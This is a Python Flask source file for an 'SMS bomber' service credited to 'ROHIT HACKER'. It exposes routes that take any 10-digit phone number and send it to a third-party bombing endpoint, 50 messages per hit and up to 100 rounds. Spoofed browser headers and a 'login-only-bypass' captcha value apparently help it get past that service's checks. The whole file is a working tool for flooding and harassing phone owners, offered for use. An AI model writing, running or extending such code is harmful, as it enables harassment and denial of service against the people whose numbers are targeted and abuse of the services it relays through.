import os
from flask import Flask, request, jsonify
import requests
import threading
import time
import json
from concurrent.futures import ThreadPoolExecutor, as_completed

app = Flask(__name__)

# ==================== CONFIG ====================
TIMEOUT = 10
MAX_THREADS = 100
REQUEST_DELAY = 0.5

# ==================== API BOMBER CLASS ====================
class APIBomber:
    def __init__(self, phone):
        self.phone = phone
        self.masked_phone = "*******" + phone[-4:]
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Linux; Android 15; RMX3782 Build/AP3A.240617.008; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/150.0.7871.183 Mobile Safari/537.36'
        })
    
    def callbomberpro(self):
        url = "https://api.callbomberpro.shop/api/bomber/mix"
        payload = {
            "phone": self.phone,
            "amount": 50,
            "captchaId": "login-only-bypass",
            "userInput": "login-only-bypass",
            "mode": "free",
            "isPaid": False
        }
        headers = {
            'User-Agent': "Mozilla/5.0 (Linux; Android 15; RMX3782 Build/AP3A.240617.008; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/150.0.7871.183 Mobile Safari/537.36",
            'Accept': "application/json, text/plain, */*",
            'Accept-Encoding': "gzip, deflate, br, zstd",
            'Content-Type': "application/json",
            'sec-ch-ua-platform': "\"Android\"",
            'sec-ch-ua': "\"Not;A=Brand\";v=\"8\", \"Chromium\";v=\"150\", \"Android WebView\";v=\"150\"",
            'sec-ch-ua-mobile': "?1",
            'origin': "https://callbomberpro.shop",
            'x-requested-with': "mark.via.gp",
            'sec-fetch-site': "same-site",
            'sec-fetch-mode': "cors",
            'sec-fetch-dest': "empty",
            'referer': "https://callbomberpro.shop/",
            'accept-language': "en-GB,en-US;q=0.9,en;q=0.8",
            'priority': "u=1, i"
        }
        try:
            r = self.session.post(url, json=payload, headers=headers, timeout=TIMEOUT)
            success = r.status_code == 200
            return {"name": "CallBomberPro", "status": r.status_code, "success": success, "response": r.text[:100] if success else "FAIL"}
        except Exception as e:
            return {"name": "CallBomberPro", "status": "FAIL", "error": str(e)[:30], "success": False}
    
    def attack_round(self):
        apis = [
            (self.callbomberpro, "CallBomberPro"),
        ]
        
        results = []
        with ThreadPoolExecutor(max_workers=min(MAX_THREADS, len(apis))) as executor:
            futures = {executor.submit(func): name for func, name in apis}
            for future in as_completed(futures):
                result = future.result()
                results.append(result)
        
        return results

# ==================== ROUTES ====================

@app.route('/', methods=['GET'])
def home():
    return jsonify({
        "status": "online",
        "service": "NEUTRON SMS BOMBER API",
        "version": "5.0 - CALLBOMBERPRO EDITION",
        "developer": "ROHIT HACKER",
        "endpoints": {
            "/bomb/<phone>": "GET - Single round attack (50 SMS)",
            "/bomb/<phone>/<rounds>": "GET - Multiple rounds attack",
            "/status": "GET - API status",
            "/apis": "GET - List all APIs"
        }
    })

@app.route('/bomb/<phone>', methods=['GET'])
def bomb_direct(phone):
    if len(phone) != 10 or not phone.isdigit():
        return jsonify({"error": "Invalid phone number (must be 10 digits)"}), 400
    
    masked = "*******" + phone[-4:]
    bomber = APIBomber(phone)
    results = bomber.attack_round()
    
    success_count = sum(1 for r in results if r.get('success', False))
    fail_count = len(results) - success_count
    
    return jsonify({
        "status": "completed",
        "target": masked,
        "round": 1,
        "total_apis": len(results),
        "success_count": success_count,
        "failed_count": fail_count,
        "results": results
    })

@app.route('/bomb/<phone>/<int:rounds>', methods=['GET'])
def bomb_direct_rounds(phone, rounds):
    if len(phone) != 10 or not phone.isdigit():
        return jsonify({"error": "Invalid phone number (must be 10 digits)"}), 400
    
    if rounds > 100:
        rounds = 100
    if rounds < 1:
        rounds = 1
    
    masked = "*******" + phone[-4:]
    bomber = APIBomber(phone)
    all_results = []
    total_success = 0
    total_failed = 0
    
    for round_num in range(1, rounds + 1):
        results = bomber.attack_round()
        success_count = sum(1 for r in results if r.get('success', False))
        fail_count = len(results) - success_count
        total_success += success_count
        total_failed += fail_count
        
        all_results.append({
            "round": round_num,
            "success": success_count,
            "failed": fail_count,
            "details": results
        })
        
        if round_num < rounds:
            time.sleep(REQUEST_DELAY)
    
    return jsonify({
        "status": "completed",
        "target": masked,
        "total_rounds": rounds,
        "total_apis": 1,
        "total_success": total_success,
        "total_failed": total_failed,
        "rounds": all_results
    })

@app.route('/status', methods=['GET'])
def status():
    return jsonify({
        "status": "online",
        "service": "NEUTRON SMS BOMBER - CALLBOMBERPRO EDITION",
        "threads": MAX_THREADS,
        "timeout": TIMEOUT,
        "apis": 1,
        "developer": "ROHIT HACKER",
        "powered_by": "NEUTRON ENGINE"
    })

@app.route('/apis', methods=['GET'])
def list_apis():
    apis = ["CallBomberPro (50 SMS per hit)"]
    return jsonify({
        "total": len(apis),
        "apis": apis,
        "status": "active"
    })

# ==================== MAIN ====================
if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    print("""
    ╔═══════════════════════════════════════════════════════╗
    ║   🚀 NEUTRON SMS BOMBER - CALLBOMBERPRO EDITION     ║
    ╠═══════════════════════════════════════════════════════╣
    ║   Developer: ROHIT HACKER                           ║
    ║   API: CallBomberPro (50 SMS per hit)              ║
    ║   Server: http://0.0.0.0:%s                      ║
    ║   TOTAL SMS PER ROUND: 50 🚀                       ║
    ║   FAST MODE: ON ⚡                                 ║
    ╚═══════════════════════════════════════════════════════╝
    """ % port)
    app.run(host='0.0.0.0', port=port, debug=False, threaded=True)